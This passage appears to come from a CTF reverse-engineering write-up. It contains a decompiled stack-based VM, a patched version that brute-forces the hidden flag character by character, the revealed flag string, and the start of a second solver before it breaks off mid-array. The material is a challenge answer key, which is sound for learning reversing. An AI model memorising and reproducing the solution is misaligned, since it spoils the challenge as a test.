    1,  85,   0,   0,   1, 224,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   1,   0,   0,
    1, 222,   0,   0,   1, 234,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   2,   0,   0,
    1, 188,   1,   0,   1, 244,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   3,   0,   0,
    1, 128,   1,   0,   1, 254,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   8,   0,   0,
    1,   1,   0,   0,   4,   0,   0,   0,   1,   1,
    95,   0,   1,  10,   1,   0,  10,   0,   0,   0,
    1, 112,   1,   0,   9,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    7,   0,   0,   0,   5,   8,   0,   0,   1,   2,
    0,   0,   4,   0,   0,   0,   1,   2,  70,   0,
    1,  22,   1,   0,  10,   0,   0,   0,   1, 112,
    1,   0,   9,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   7,   0,
    0,   0,   5,   8,   0,   0,   1,   3,   0,   0,
    4,   0,   0,   0,   1,   3, 117,   0,   1,  34,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   1,   0,   0,   1, 220,   0,   0,   1,  44,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   2,   0,   0,   1, 124,   1,   0,   1,  54,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   3,   0,   0,   1,   8,   1,   0,   1,  64,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   3,   0,   0,   1, 232,   3,   0,   1,  74,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   1,  67,   0,   0,
    8,   0,   0,   0,   1, 111,   0,   0,   8,   0,
    0,   0,   1, 110,   0,   0,   8,   0,   0,   0,
    1, 103,   0,   0,   8,   0,   0,   0,   1, 114,
    0,   0,   8,   0,   0,   0,   1,  97,   0,   0,
    8,   0,   0,   0,   1, 116,   0,   0,   8,   0,
    0,   0,   1, 117,   0,   0,   8,   0,   0,   0,
    1, 108,   0,   0,   8,   0,   0,   0,   1,  97,
    0,   0,   8,   0,   0,   0,   1, 116,   0,   0,
    8,   0,   0,   0,   1, 105,   0,   0,   8,   0,
    0,   0,   1, 111,   0,   0,   8,   0,   0,   0,
    1, 110,   0,   0,   8,   0,   0,   0,   1, 115,
    0,   0,   8,   0,   0,   0,   1,  33,   0,   0,
    8,   0,   0,   0,   1,  10,   0,   0,   8,   0,
    0,   0,  12,   0,   0,   0,   1,  84,   0,   0,
    8,   0,   0,   0,   1, 114,   0,   0,   8,   0,
    0,   0,   1, 121,   0,   0,   8,   0,   0,   0,
    1,  44,   0,   0,   8,   0,   0,   0,   1,  65,
    0,   0,   8,   0,   0,   0,   1, 103,   0,   0,
    8,   0,   0,   0,   1,  97,   0,   0,   8,   0,
    0,   0,   1, 105,   0,   0,   8,   0,   0,   0,
    1, 110,   0,   0,   8,   0,   0,   0,   1,  33,
    0,   0,   8,   0,   0,   0,   1,  10,   0,   0,
    8,   0,   0,   0,  12,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0
};
unsigned __int64 __fastcall vm(int *a1);
char good_flag[0x40] = "DASCTF{h1Den_Vm_I3_Soo0_Fun_!}";
int flag_size = 0;
int * s_ptr = (int*)(&s[0]);
unsigned int *__fastcall vm_parse(unsigned int a1, unsigned char *a2, unsigned int *a3)
{
    int v3; // eax
    unsigned int *result; // rax

    *a2 = a1;
    v3 = (unsigned __int8)*a2;
    if ( v3 == 6 )
    {
        result = a3;
        *a3 = a1 >> 8;
    }
    else
    {
        if ( (unsigned __int8)*a2 > 6u )
            goto LABEL_9;
        if ( v3 == 1 )
        {
            result = a3;
            *a3 = a1 >> 8;
            return result;
        }
        if ( v3 == 5 )
        {
            result = a3;
            *a3 = a1 >> 8;
        }
        else
        {
            LABEL_9:
            result = a3;
            *a3 = 0;
        }
    }
    return result;
}
__int64 __fastcall vm_push(int *a1, int a2)
{
    unsigned int v2; // eax
    __int64 v3; // rcx
    __int64 result; // rax

    if ( (unsigned int)a1[501] > 0x63 )
    {
        puts("trying to push to an already full stack!");
        _exit(-1);
    }
    v2 = a1[501];
    a1[501] = v2 + 1;
    v3 = v2 + 500LL;
    result = (unsigned int)a2;
    a1[v3 + 2] = a2;
    return result;
}
int *__fastcall vm_pop(int *a1)
{
    int *result; // rax

    result = a1;
    --a1[501];
    return result;
}
__int64 __fastcall vm_add(int *a1)
{
    int v2; // [rsp+18h] [rbp-8h]

    if ( (unsigned int)a1[501] <= 1 )
    {
        puts("add instruction cannot be executed with less than two stack elements!");
        _exit(-1);
    }
    v2 = a1[--a1[501] + 502];
    int v3 = a1[--a1[501] + 502];
    printf("%d + %d\n", v2,v3);
    return vm_push(a1, v3 + v2);
}
__int64 __fastcall vm_and(int *a1)
{
    int v2; // [rsp+18h] [rbp-8h]

    if ( (unsigned int)a1[501] <= 1 )
    {
        puts("and instruction cannot be executed with less than two stack elements!");
        _exit(-1);
    }
    v2 = a1[--a1[501] + 502];
    int v3 = a1[--a1[501] + 502];
    printf("%d | %d = %d\n", v2,v3, v2|v3);
    return vm_push(a1,  v3 | (unsigned int)v2);
}
__int64 __fastcall vm_lsh(int *a1, char a2)
{
    if ( a1[501] ){
        int v2 = a1[--a1[501] + 502];
        printf("%d << %d = 0x%x\n", v2,a2, v2 << a2);
        return vm_push(a1, v2 << a2);
    }
    puts("lsh instruction cannot be executed with a empty stack!");
    _exit(-1);
    return vm_push(a1, a1[--a1[501] + 502] << a2);
}
__int64 __fastcall vm_rsh(int *a1, char a2)
{
    if ( a1[501] ){
        int v2 = a1[--a1[501] + 502];
        printf("%d >> %d = 0x%x\n", v2,a2, v2 >> a2);
        return vm_push(a1, v2 >> a2);
    }

    puts("rsh instruction cannot be executed with a empty stack!");
    _exit(-1);
    return vm_push(a1, (unsigned int)a1[--a1[501] + 502] >> a2);
}
unsigned __int64 __fastcall vm_read(int *a1)
{
    char v2; // [rsp+17h] [rbp-9h] BYREF
    unsigned __int64 v3; // [rsp+18h] [rbp-8h]

    v3 = 0;
    if ( (unsigned int)a1[501] > 0x63 )
    {
        puts("read instruction cannot be executed with a full stack!");
        _exit(-1);
    }
    //scanf("%c", &v2);
    //printf("[get] %c %d\n",v2,v2);
    //vm_push(a1, v2);
    vm_push(a1, good_flag[flag_size++]);
    return v3 - 0;
}
int __fastcall vm_print(int *a1)
{
    if ( a1[501] )
        return putchar((char)a1[--a1[501] + 502]);
    puts("print instruction cannot be executed with a full stack!");
    _exit(-1);
    return putchar((char)a1[--a1[501] + 502]);
}
int *__fastcall vm_jmp(int *a1)
{
    int *result; // rax

    if ( !a1[501] )
    {
        puts("jmp instruction cannot be executed with a empty stack!");
        _exit(-1);
    }
    --a1[501];
    result = a1;
    *a1 = a1[a1[501] + 502];
    return result;
}
int *__fastcall vm_be(int *a1)
{
    int *result; // rax

    if ( (unsigned int)a1[501] <= 2 )
    {
        puts("be instruction cannot be executed with less than three stack elements!");
        _exit(-1);
    }
    result = a1;
    printf("if 0x%x == 0x%x\n", a1[a1[501] - 2 + 502] , a1[a1[501] - 3 + 502]);
    if ( a1[a1[501] - 2 + 502] == a1[a1[501] - 3 + 502] )
    {
        *a1 = a1[a1[501] - 1 + 502];
        printf("[!!!]%s\n", good_flag);
    }
    else{
        //++*a1;
        a1[501] = 0;
        a1[a1[501] - 2 + 502]=0;
        a1[a1[501] - 3 + 502]=0;
        good_flag[flag_size] += 1;
        flag_size=0;
        vm(s_ptr);
        exit(0);
    }
    return result;
}
int *__fastcall vm_bl(int *a1)
{
    int *result; // rax
    int v2; // [rsp+14h] [rbp-Ch]
    unsigned int v3; // [rsp+18h] [rbp-8h]

    if ( (unsigned int)a1[501] <= 2 )
    {
        puts("bl instruction cannot be executed with less than three stack elements!");
        _exit(-1);
    }
    v2 = a1[--a1[501] - 1 + 502];
    v3 = a1[--a1[501] - 2 + 502];
    --a1[501];
    result = a1;
    if ( v3 >= a1[a1[501] - 3 + 502] ){
        printf("aaa\n");
        ++*a1;
    }
    else{
        printf("bbb\n");
        *a1 = v2;
    }

    return result;
}
unsigned __int64 __fastcall vm(int *a1)
{
    unsigned char v2; // [rsp+13h] [rbp-Dh] BYREF
    unsigned int v3; // [rsp+14h] [rbp-Ch] BYREF

    while ( 1 )
    {
        vm_parse((unsigned int)a1[*a1 + 1], &v2, &v3);
        switch ( v2 )
        {
            case 1:
                vm_push(a1, v3);
                ++*a1;
                break;
            case 2:
                vm_pop(a1);
                ++*a1;
                break;
            case 3:
                vm_add(a1);
                ++*a1;
                break;
            case 4:
                vm_and(a1);
                ++*a1;
                break;
            case 5:
                vm_lsh(a1, v3);
                ++*a1;
                break;
            case 6:
                vm_rsh(a1, v3);
                ++*a1;
                break;
            case 7:
                vm_read(a1);
                ++*a1;
                break;
            case 8:
                vm_print(a1);
                ++*a1;
                break;
            case 9:
                vm_jmp(a1);
                break;
            case 10:
                vm_be(a1);
                break;
            case 11:
                vm_bl(a1);
                break;
            case 12:
                return 0;
            default:
                continue;
        }
    }
}
unsigned __int64 vm_init()
{
    return vm((int*)s);
}

int main() {
    vm_init();
    return 0;
}
```

exp一把梭

```c
#include <iostream>
#include <vector>
#include <string>
#include <cctype>
#include <unordered_map>
#include <unordered_set>
using namespace std;
unsigned char s[] ={
    0,   0,   0,   0,   7,   0,   0,   0,   1,   1,
    0,   0,   3,   0,   0,   0,   1,  69,   0,   0,
    1,   8,   0,   0,  10,   0,   0,   0,   1, 112,
    1,   0,   9,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   7,   0,
    0,   0,   1,   2,   0,   0,   3,   0,   0,   0,
    1,  67,   0,   0,   1,  19,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   1,   3,   0,   0,
    3,   0,   0,   0,   1,  86,   0,   0,   1,  30,
    0,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    1,   1,   0,   0,   3,   0,   0,   0,   1,  68,
    0,   0,   1,  41,   0,   0,  10,   0,   0,   0,
    1, 112,   1,   0,   9,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    7,   0,   0,   0,   1,   2,   0,   0,   3,   0,
    0,   0,   1,  86,   0,   0,   1,  52,   0,   0,
    10,   0,   0,   0,   1, 112,   1,   0,   9,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   7,   0,   0,   0,   1,   3,
    0,   0,   3,   0,   0,   0,   1,  73,   0,   0,
    1,  63,   0,   0,  10,   0,   0,   0,   1, 112,
    1,   0,   9,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   7,   0,
    0,   0,   5,   8,   0,   0,   1,   1,   0,   0,
    4,   0,   0,   0,   1,   1, 123,   0,   1,  75,
    0,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   8,   0,   0,   1,   2,   0,   0,   4,   0,
    0,   0,   1,   2, 104,   0,   1,  87,   0,   0,
    10,   0,   0,   0,   1, 112,   1,   0,   9,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   7,   0,   0,   0,   5,   8,
    0,   0,   1,   3,   0,   0,   4,   0,   0,   0,
    1,   3,  49,   0,   1,  99,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   8,   0,   0,
    1,   1,   0,   0,   4,   0,   0,   0,   1,   1,
    68,   0,   1, 111,   0,   0,  10,   0,   0,   0,
    1, 112,   1,   0,   9,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    7,   0,   0,   0,   5,   8,   0,   0,   1,   1,
    0,   0,   4,   0,   0,   0,   1,   1, 101,   0,
    1, 123,   0,   0,  10,   0,   0,   0,   1, 112,
    1,   0,   9,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   7,   0,
    0,   0,   5,   8,   0,   0,   1,   2,   0,   0,
    4,   0,   0,   0,   1,   2, 110,   0,   1, 135,
    0,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   8,   0,   0,   1,   3,   0,   0,   4,   0,
    0,   0,   1,   3,  95,   0,   1, 147,   0,   0,
    10,   0,   0,   0,   1, 112,   1,   0,   9,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   7,   0,   0,   0,   1,   1,
    0,   0,   3,   0,   0,   0,   1,  87,   0,   0,
    1, 158,   0,   0,  10,   0,   0,   0,   1, 112,
    1,   0,   9,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   7,   0,
    0,   0,   1,   2,   0,   0,   3,   0,   0,   0,
    1, 111,   0,   0,   1, 169,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   1,   3,   0,   0,
    3,   0,   0,   0,   1,  98,   0,   0,   1, 180,
    0,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    1,   1,   0,   0,   3,   0,   0,   0,   1,  74,
    0,   0,   1, 191,   0,   0,  10,   0,   0,   0,
    1, 112,   1,   0,   9,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    7,   0,   0,   0,   1,   2,   0,   0,   3,   0,
    0,   0,   1,  53,   0,   0,   1, 202,   0,   0,
    10,   0,   0,   0,   1, 112,   1,   0,   9,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   7,   0,   0,   0,   1,   3,
    0,   0,   3,   0,   0,   0,   1,  98,   0,   0,
    1, 213,   0,   0,  10,   0,   0,   0,   1, 112,
    1,   0,   9,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   7,   0,
    0,   0,   1,   2,   0,   0,   3,   0,   0,   0,
    1,  85,   0,   0,   1, 224,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   1,   0,   0,
    1, 222,   0,   0,   1, 234,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   2,   0,   0,
    1, 188,   1,   0,   1, 244,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   3,   0,   0,
    1, 128,   1,   0,   1, 254,   0,   0,  10,   0,
    0,   0,   1, 112,   1,   0,   9,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   7,   0,   0,   0,   5,   8,   0,   0,
    1,   1,   0,   0,   4,   0,   0,   0,   1,   1,
    95,   0,   1,  10,   1,   0,  10,   0,   0,   0,
    1, 112,   1,   0,   9,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   2,   0,   0,   0,
    7,   0,   0,   0,   5,   8,   0,   0,   1,   2,
    0,   0,   4,   0,   0,   0,   1,   2,  70,   0,
    1,  22,   1,   0,  10,   0,   0,   0,   1, 112,
    1,   0,   9,   0,   0,   0,   2,   0,   0,   0,
    2,   0,   0,   0,   2,   0,   0,   0,   7,   0,
    0,   0,   5,   8,   0,   0,   1,   3,   0,   0,
    4,   0,   0,   0,   1,   3, 117,   0,   1,  34,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   1,   0,   0,   1, 220,   0,   0,   1,  44,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   2,   0,   0,   1, 124,   1,   0,   1,  54,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   3,   0,   0,   1,   8,   1,   0,   1,  64,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   7,   0,   0,   0,
    5,   3,   0,   0,   1, 232,   3,   0,   1,  74,
    1,   0,  10,   0,   0,   0,   1, 112,   1,   0,
    9,   0,   0,   0,   2,   0,   0,   0,   2,   0,
    0,   0,   2,   0,   0,   0,   1,  67,   0,   0,
    8,   0,   0,   0,   1, 111,   0,   0,   8,   0,
    0,   0,   1, 110,   0,   0,   8,   0,   0,   0,
    1, 103,   0,   0,   8,   0,   0,   0,   1, 114,
    0,   0,   8,   0,   0,   0,   1,  97,   0,   0,
    8,   0,   0,   0,   1, 116,   0,   0,   8,   0,
    0,   0,   1, 117,   0,   0,   8,   0,   0,   0,
    1, 108,   0,   0,   8,   0,   0,   0,   1,  97,
    0,   0,   8,   0,   0,   0,   1, 116,   0,   0,
    8,   0,   0,   0,   1, 105,   0,   0,   8,   0,
    0,   0,   1, 111,   0,   0,   8,   0,   0,   0,
    1, 110,   0,   0,   8,   0,   0,   0,   1, 115,
    0,   0,   8,   0,   0,   0,   1,  33,   0,   0,
    8,   0,   0,   0,   1,  10,   0,   0,   8,   0,
    0,   0,  12,   0,   0,   0,   1,  84,   0,   0,
    8,   0,   0,   0,   1, 114,   0,   0,   8,   0,
    0,   0,   1, 121,   0,   0,   8,   0,   0,   0,
    1,  44,   0,   0,   8,   0,   0,   0,   1,  65,
    0,   0,   8,   0,   0,   0,   1, 103,   0,   0,
    8,   0,   0,   0,   1,  97,   0,   0,   8,   0,
    0,   0,   1, 105,   0,   0,   8,   0,   0,   0,
    1, 110,   0,   0,   8,   0,   0,   0,   1,  33,
    0,   0,   8,   0,   0,   0,   1,  10,   0,   0,
    8,   0,   0,   0,  12,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
